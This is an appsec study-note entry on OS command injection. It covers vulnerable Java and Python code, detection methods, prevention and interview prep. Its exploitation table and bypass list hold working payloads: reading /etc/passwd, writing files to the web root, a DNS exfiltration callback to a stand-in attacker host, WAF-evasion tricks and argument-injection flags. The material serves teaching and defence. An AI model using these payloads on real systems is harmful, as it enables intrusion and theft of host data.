<!-- status: done -->
## WEB-INJ-05 · OS Command Injection {#web-inj-05}


> **Level** Intermediate · **Prereqs** [Source→Sink](#web-fnd-03) · **Goal** detect and exploit OS command injection safely.  
> **Lab** [PortSwigger Web Security Academy](https://portswigger.net/web-security/os-command-injection)  
> **🔧 Payload bank** [Command Injection](#web-hunt-04)

> ⚠ **Lab / authorised use only — can modify data, run code, or disrupt service.** Use non-destructive proofs; never run in production.

### At a glance
**Definition:** OS command injection lets an attacker execute commands on the host operating system through a vulnerable application — typically where the app passes user input into a system/shell call.
**Think of it like:** asking the front desk to "ping this address", then adding "; and also read out the master key list" on the same slip — a careless desk does both.
**Maps to:** the shell = the sink · the extra command after a separator = your injected instruction · the fix = a safe platform API that never invokes a shell.
**Placement:** OWASP **2025 A05 Injection** (2021 A03) · **CWE-78**

### How it works
Vulnerable pattern (Java) — request parameters concatenated into an `exec` call:
```java
String cmd = request.getParameter("command");
String arg = request.getParameter("arg");
Runtime.getRuntime().exec(cmd + " " + arg);   // arbitrary command execution
```
**Types:** **in-band** (the command's output appears in the HTTP response) and **blind** (no output returned).

### Impact
- **Confidentiality:** view sensitive information.
- **Integrity:** alter application content.
- **Availability:** delete content.
Command execution on the host is typically full server compromise.

### Where to look
Any feature that pings, looks up (nslookup/whois), converts (image/PDF), or runs an external tool with user-supplied arguments.

### How to find it
**Black-box**
1. Map every place the app appears to interact with the OS.
2. Fuzz with shell metacharacters: `&` `&&` `|` `||` `;` newline `` ` `` `$()`.
3. In-band: read the response for a second command's output. Blind: trigger a time delay, write output to the web root, or open an out-of-band channel.

**White-box**
1. Review source for input vectors passed into functions that execute system commands, then confirm on the running app.

### Exploitation SOP
| Case | Payload (appended to a legitimate value such as `127.0.0.1`) | Signal |
|---|---|---|
| In-band | `127.0.0.1 && cat /etc/passwd &` · `127.0.0.1 | cat /etc/passwd &` | second command's output appears |
| Blind — time delay | `127.0.0.1 && sleep 10 &` · `127.0.0.1 && ping -c 10 127.0.0.1 &` | response hangs ~10 s |
| Blind — file write | `127.0.0.1 & whoami > /var/www/static/whoami.txt &` | retrieve the file in a browser |
| Blind — out-of-band | `127.0.0.1 & nslookup kgji2ohoyw.web-attacker.com &` · `nslookup \`whoami\`.kgji2ohoyw.web-attacker.com &` | DNS callback (exfiltrates `whoami`) |

**Filter / WAF bypass (when characters or keywords are blocked):** [HackTricks · PayloadsAllTheThings]
- **Spaces blocked:** `${IFS}` (`cat${IFS}/etc/passwd`), `cat</etc/passwd`, brace expansion `{cat,/etc/passwd}`, `$IFS$9`.
- **Keyword/command blocked:** break it with quotes or concatenation — `c""at`, `w'h'oami`, `/bin/c\at`, `$(printf '\143\141\164')`.
- **Slash/path blocked:** `${PATH:0:1}` yields `/`; env-var slicing builds characters.
- **Blind confirm:** `sleep`, `ping -c`, DNS/HTTP callback, or write to a readable path.
- **More bypasses [PayloadsAllTheThings]:** wildcard globbing to avoid literal paths (`/???/??t /???/p??s??` for `cat /etc/passwd`); backslash/newline splitting; `$@`/`$()`/`${IFS}` tricks; random case on Windows (`wHoAmi`); `--` to drop everything after the injection so trailing args don't break it.

**Argument injection [PayloadsAllTheThings].** When the sink is a safe argument list (no shell) but you control one argument of a known binary, a crafted **flag** can still run code or write files — there's no `;`/`|` needed. Examples: `curl … -o webshell.php` (write a file), `ssh '-oProxyCommand="touch /tmp/foo"' …`, `psql -o'|id>/tmp/foo'`, `chrome '--gpu-launcher="id"'`. Mitigation: prefix untrusted values so they can't start with `-` (e.g. `./`), or validate against an allow-list; Sonar's *Argument Injection Vectors* lists exploitable flags per binary.

### Vulnerable vs secure code
```java
// ❌ vulnerable: user input into a shell call
Runtime.getRuntime().exec(cmd + " " + arg);
```
```python
# ❌ shell=True with concatenation
subprocess.run("ping " + host, shell=True)
# ✅ argument list, no shell: input can't become a new command
subprocess.run(["ping", "-c", "1", host])
```
Prefer a safe platform API over the shell entirely, e.g. `mkdir()` instead of `system("mkdir /dir_name")`.

### Prevention
- **Most effective:** never call out to OS commands from application code — use safer platform APIs.
- **If unavoidable:** strong **allow-list** input validation (permitted values only) and validate the input is exactly as expected. Use an argument list, never a shell string.

### Tools, commands & labs
Web Application Vulnerability Scanners; Burp Collaborator for blind/out-of-band confirmation. Covered in the Command Injection slide deck.

### Interview Q&A
**Q: How do you find and fix OS command injection?** "I look for features that shell out — ping, lookups, file conversion — and fuzz the input with shell metacharacters like `;`, `&&`, `|`, `$()`. In-band I read the second command's output; blind I use a time delay, a file write to the web root, or a DNS callback with `nslookup`. The fix is to avoid the shell entirely and use a safe platform API; if I must run a command, I use an argument list and allow-list the input."

### Revision box
- Command injection = input into an OS/shell call → RCE (CWE-78).
- Separators: `& && | || ; \n` `` `cmd` `` `$(cmd)`.
- Blind confirmation: delay / file-write / DNS callback.
- Fix: **safe platform API**, argument list (no `shell=True`), allow-list.

☐ Any ping/lookup/convert/run feature? ☐ Does a metacharacter yield a second command's output? ☐ Blind confirmed? ☐ Fixed with a safe API / allow-list?

### Common mistakes & conflicts
- Relying on escaping instead of avoiding the shell.
- Forgetting blind command injection has no visible output — confirm out-of-band.

### Related topics
[WEB-INJ-06 · SSTI](#web-inj-06) (escalates to command execution) · [WEB-SRV-02 · SSRF](#web-srv-02) · [WEB-SRV-04 · Deserialization](#web-srv-04) (other RCE routes) · **Applied:** [WEB-THM-03 · Cypher Stream](#web-thm-03) (command injection as the foothold → root)

### Sources
Command Injection slide deck · Web_Security_Complete_Reference.docx (ch.2) · AppSec_SUPER_Study_Note.md (§5) · Offensive-Security-Playbook-OneNote-Notes.md (§5.2) · [PayloadsAllTheThings] *Command Injection* (wildcard/space/case bypasses, argument injection, `--` trick)
